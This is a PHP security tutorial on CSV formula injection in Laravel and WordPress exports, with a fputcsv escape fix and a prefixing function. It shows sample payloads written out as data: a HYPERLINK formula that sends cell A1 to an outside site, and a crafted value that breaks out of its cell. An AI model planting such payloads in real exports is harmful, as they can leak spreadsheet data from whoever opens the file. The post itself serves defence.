---
categories: [PHP, Laravel, WordPress]
title: "CSV Formula Injection: When an Export Turns User Input Into a Formula"
seoTitle: "CSV Injection in PHP: Safe fputcsv Exports for Laravel and WordPress Sites"
date: 2026-12-27
description: "A value such as =1+2 saved by a visitor can be read as a formula when an admin opens the CSV export. A local PHP and LibreOffice demo, the fputcsv escape pitfall and a small fix."
summary: "In a local demo with PHP 8.4.23 and LibreOffice 26.8, exported values starting with = were evaluated when formula evaluation was enabled on import. With the default fputcsv escape character, a crafted value also broke out into a new formula cell. Passing escape: '' and prefixing risky text values stopped both in the demo."
tags: ["php", "laravel", "wordpress", "security", "csv"]
hero: "posts/php-csv-formula-injection-hero.webp"
heroAlt: "A glowing teal spreadsheet grid on a dark background with one amber cell, next to a shield with a check mark"
---

*This lesson was drafted with AI assistance and checked against the PHP manual, the OWASP page on CSV injection and the Laravel documentation. The results come from a local demo (PHP 8.4.23, LibreOffice 26.8.3) run on 27 Dec 2026. LibreOffice imported each file headless with its "evaluate formulas" CSV import option turned on. Microsoft Excel and Google Sheets were not tested.*

Many admin panels have an "Export to CSV" button for orders, users or contact form entries. A CSV file is plain text, but a spreadsheet program can treat a cell that starts with `=` as a formula. If a visitor typed that text, the formula runs on the computer of whoever opens the export, not on your server. This is called CSV injection or formula injection.

## What the demo showed

A plain export wrote these values with `fputcsv()`:

| Stored value | After import in LibreOffice |
|---|---|
| `=1+2` | `3` |
| `=HYPERLINK("https://example.com/?c="&A1,"Open")` | A formula cell showing `Open` |
| `+1+2`, `-1+2`, `@SUM(1,2)` | Kept as text |

The second formula builds a link that carries the content of cell A1 to another site if someone clicks it.

Only `=` was evaluated in this setup. That does not make the others safe: OWASP lists `=`, `+`, `-`, `@`, tab, carriage return, line feed and the full-width forms `＝ ＋ － ＠` as characters a cell should not start with.

## The fputcsv() escape pitfall

Checking only the first character of a value is not enough if the value can end its own cell. `fputcsv()` has a proprietary escape character, a backslash by default. A quote that follows it is not doubled.

The demo stored this value, which starts with a harmless `x`:

```text
x\",=1+2,\"
```

With the default escape, the export line was:

```text
breakout,"x\",=1+2,\""
```

LibreOffice read the quote after the backslash as the end of the cell, and the next cell was evaluated to `3`.

With the escape set to an empty string, the quote was doubled and the whole value stayed in one cell:

```php
fputcsv($out, $row, separator: ',', enclosure: '"', escape: '');
```

```text
breakout,"x\"",=1+2,\"""
```

The PHP manual recommends setting `escape` to the empty string. Relying on its default is also deprecated since PHP 8.4.

## Neutralise risky text values

`escape: ''` keeps values inside their cells, but `=1+2` is still a formula. Prefix risky text with a single quote before writing it:

```php
function csv_safe(mixed $value): string
{
    $value = (string) $value;

    if (is_numeric($value)) {
        return $value; // keep real numbers such as -250
    }

    return preg_match('/^[=+\-@\t\r\n＝＋－＠]/u', $value) === 1
        ? "'" . $value
        : $value;
}
```

In the demo, every formula payload stayed as text after this change, and `-250` stayed a number. The quote is visible in the cell, which is expected.

## Use it in an export

**Laravel:**

```php
return response()->streamDownload(function () {
    $out = fopen('php://output', 'w');
    fputcsv($out, ['Name', 'Email', 'Message'], ',', '"', '');

    foreach (Contact::query()->lazyById() as $contact) {
        $row = [$contact->name, $contact->email, $contact->message];
        fputcsv($out, array_map('csv_safe', $row), ',', '"', '');
    }

    fclose($out);
}, 'contacts.csv', ['Content-Type' => 'text/csv']);
```

Put this behind the same authorization check as the page that lists the data.

**WordPress:** use the same two lines, `array_map('csv_safe', $row)` and the explicit `fputcsv()` arguments, in your export handler, after checking a nonce and the user's capability. If a plugin creates the export, test it rather than assuming.

## Limits of this fix

OWASP says there is no single sanitisation that is safe for every spreadsheet program and every program that reads the file later. It also warns that Excel may drop such prefixes when a file is saved and opened again, and describes a tab prefix for files meant to be read in Excel. If another system imports your CSV, the added character becomes part of its data. Test with the program your users actually open.

## Checklist

1. Pass `escape: ''` to every `fputcsv()` call.
2. Prefix text values that start with a formula character.
3. Apply it to every column that holds outside input, including names and addresses.
4. Submit `=1+2` through your own form on a local or staging copy, export, and check that the cell shows text, not `3`.

## Sources

- [OWASP: CSV Injection](https://owasp.org/www-community/attacks/CSV_Injection)
- [PHP: fputcsv()](https://www.php.net/manual/en/function.fputcsv.php)
- [Laravel: HTTP Responses, streamed downloads](https://laravel.com/docs/responses#streamed-downloads)
